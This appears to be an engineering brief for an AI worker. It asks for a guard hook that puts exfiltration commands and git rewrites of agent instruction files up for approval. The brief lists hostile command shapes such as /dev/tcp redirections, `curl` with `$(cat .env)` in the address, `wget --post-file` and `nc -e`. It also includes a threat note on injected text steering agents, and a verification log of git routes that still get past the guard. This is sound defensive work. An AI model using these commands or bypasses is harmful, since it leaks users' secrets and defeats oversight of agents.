# 351: the known open sends ask; git cannot rewrite a tracked instruction file with no card; two leftovers of brief 350

You are a worker. Your rules are `.claude/agents/builder.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard, sends, instruction files
- **Way of working:** turn-based
- **Runs on:** Opus 5.5, high, local, own worktree (the tests' fence and the paths are Windows things)
- **Base:** `main` (add-on `VERSION` 186; take 187)
- **Approach first:** yes. Write your approach under "Approach" and stop until it is approved

## Goal

The ledger of 17 December 2026 ruled: the box with no network is not built for the beta; the known open sends are closed by the list, as recorded debt. This brief does that, and closes what sits beside it in the same modules.

1. **Sends that go with no card ask on the send card:** bash's own `/dev/tcp/…` and `/dev/udp/…` arrows, `telnet`, `socat`, `openssl s_client`, `bitsadmin` (upload), `certutil -urlcache`, and a request that carries a substitution or a file in its address or body: `curl "URL?k=$(cat .env)"`, `wget URL` with `--post-file`/`--post-data`/a substitution, `Invoke-WebRequest` the same, `nslookup`/`ping` of a name holding a substitution. The table is in brief 346's Approach ("goes" rows).
2. **Git rewriting a tracked instruction file asks on the instruction card:** `git checkout .`, `git checkout -f`, `git restore .`, `git reset --hard`, `git stash` (and `stash -u`, `stash pop`), where the folder holds an instruction file git tracks. Where it holds none, they go as today.
3. **Two leftovers of brief 350** (known issues, "What brief 350 leaves in the guard"): the table of programs that walk is open at a folder that holds the data folder (`Compress-Archive -Path ~`, `ugrep -r ~`, `grep --rec ~`, `7z u ~`); a write with a tail after a made path (`echo x > "$(cat where.txt)"/y`) gets the untrue "outside the Workspace's folder" card and should get the cannot-read card.

The two questions: it solves today's problem if each line above has a test that failed before and passes after, in the three places and a Loop's run; it makes the next change easier if "is this a send" keeps one owner (`outside.py`) and the list is one table a reader can extend in one line, and if the git rule sits with the instruction rule (`instructions.py`), not as a second list elsewhere.

## Read first

- `docs/decisions/ledger.md`, 16 and 17 December 2026.
- `docs/process/briefs/346-where-a-send-should-be-stopped.md` (Approach: what judges a send today, file and line; the table of roads) and `349-*.md` (why no box).
- `docs/process/known-issues.md`: "Sends and rewrites the guard has never asked about", "What brief 350 leaves in the guard", "Instruction files in a folder are read by the engine and nothing guards them".
- `docs/process/briefs/350-*.md` (Report, both parts, and Verification) and review `352-*.md`: what was decided, so nothing is undone.
- `joybot-engine/addon/joybot/outside.py`, `instructions.py`, `bash_reaches.py`, `bash_runs.py`, `bash_writes.py`, `folder.py`, `own_places.py`, `handed.py`.

## In scope

The add-on's guard modules named above; their tests in `joybot-engine/tests/`; `VERSION` and its pin in `test_tool_lines.py`; "Approach" and "Report" here.

## Not in scope

A box, a firewall rule, a second shell (ledger, 17 December). A program written a moment ago and then run, `npm install`, the engine's own web tools: recorded, not this brief's. A search of the whole home folder that is refused (it needs a new sentence, the Owner's). New words on a card: reuse the sentences that exist. The engine's folders. `sent_files.py`.

## Constraints

- Tests first. No kept test loses or changes a line without saying so under "Approach" and getting a yes.
- **Count the cost to an ordinary person** against `main`, in each place: the 100 ordinary lines, the recorded lines, and at least these, which must still go: `git fetch`, `git fetch origin`, `git pull`, `git clone https://github.com/x/y`, `git status`, `git checkout main`, `git checkout -b x`, `git stash list`, `curl https://example.com`, `wget https://example.com/file.zip`, `ping example.com`, `nslookup example.com`, `npm install`. A plain download or a plain fetch is not a send. Say what you decide for `git fetch URL` and `git clone URL` with a substitution in the address, and why.
- A test or probe judges a line at the hook and never runs it. A line run in real bash uses only programs that cannot reach the network.
- Change nothing shared by the whole Windows session or computer (shared objects, services, the registry, another program's folders); a permission is added to, never replaced, and read back.
- For the git rule: say how the guard knows a file is tracked without running git on an Agent's say-so in a folder it does not trust (known issues, review 283: a folder can start a program through git). Reading `.git` by hand, or asking whenever an instruction file is there, are both allowed answers; running `git` in the folder is not, unless you show it starts nothing.
- No new dependency. [The code standard](../../engineering/code-standard.md) holds: name the one module that owns each rule.
- Pull with `git pull --no-rebase`. Stop at the second occurrence of any error.

## Threat note

An Agent, or text it read on a page, wants to send a key out or to make the next Agent follow other instructions. It will use a program the list does not name, put the key in an address, or let git overwrite `AGENTS.md` from a commit it made. What the check proves: each road named here asks, in and out of a Workspace, and is refused in a Loop's run; ordinary downloads, fetches and git work still go. What it does not prove: that no send is left. A list cannot be complete (ledger, 16 December); the Report says what stays open.

## Skills to load

`tdd`, `agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

On Windows, from the root, tools active:

1. New tests for points 1 to 3 fail on `main` and pass on the branch, each in the three places and a Loop's run; the lines that must still go (Constraints) are a kept test.
2. `& $env:__HERMES_TEST_PYTHON -m pytest joybot-engine/tests/test_guard_hooks.py joybot-engine/tests/test_bash_reads.py joybot-engine/tests/test_own_places.py joybot-engine/tests/test_folder.py joybot-engine/tests/test_handed.py joybot-engine/tests/test_handed_ordinary.py joybot-engine/tests/test_outside.py joybot-engine/tests/test_outside_ways_around.py joybot-engine/tests/test_instructions.py joybot-engine/tests/test_guard_actions.py joybot-engine/tests/test_tool_lines.py joybot-engine/tests/test_import_cycles.py -q -p no:cacheprovider` passes, one file at a time. On record as failing now and then under load: `test_350_reads_through_a_start_that_cannot_be_told_keep_their_verdicts_and_none_is_refused` and the two clock-bound tests in known issues; if one fails, name it and rerun it alone, and it counts as passed only if it passes alone.
3. The count of new cards against `main`, in the Report, for the ordinary and the recorded lines in each place.
4. The engine is untouched: `git diff --stat v0.23.1 -- agent gateway tui_gateway hermes_cli tools plugins cron ":(top,glob)*.py"` prints nothing.

## Stop and report if

- the same error or failed check comes a second time
- the approach has to change
- something outside the scope must be touched
- a secret or a permission is needed

## Approach

(The worker writes this first and stops: files, order of slices, risks, the check, the cost counted, and the answers to the two "say" points in Constraints.)

## Report

(The worker writes this: what was built, what was run with real output, what stays open; the two questions answered.)

## Verification

**21 December 2026, send-back 1 of 2. Not merged.**

- Run by me on `093f1c5ea43` merged with `main` in the checking folder: 14 add-on test files, 3,711 passed, 45 skipped, 1 xfailed, 1 failed, 46 minutes; the engine check printed nothing. The failure is real: `test_system.py::test_no_new_call_to_a_system_grows_outside_the_seam` names `outside.py` and `send_roads.py` for the string 'powershell'. `test_tool_lines.py` passed right after `test_guard_actions.py`: the builder's five failures did not repeat.
- Read by me: `git_index.py` and the git rule in `instructions.py`. Sizes: `outside.py` 934 (level), `instructions.py` 525, `git_index.py` 176, `send_roads.py` 106.
- Probe by me at the hook, three places and a Loop's run, judged and never run. Ask (refused in a Loop's run): the `/dev/tcp` arrows, `telnet`, `socat`, `openssl s_client`, `certutil -urlcache`, a request or a lookup with a substitution in its address, `wget --post-file`, a path or `.EXE` or `env` before the program, `nc -e`, a second host after a local one. Go: plain `curl`, `wget`, `ping`, `nslookup`, `git fetch`, `git pull`, `git clone`, `npm install`, `openssl rand`, `certutil -hashfile`, `ssh-keygen`.
- Found by me in the Bakery: with `AGENTS.md` in the last commit and taken out of the index, `git reset --hard` and `git checkout HEAD -- .` go, though git writes the commit's file over the one on disk; `git read-tree -u --reset HEAD` goes with the file tracked.
- Sent back with these. Not run: the builder's count (still owed), the real app, hosted, the whole suite.
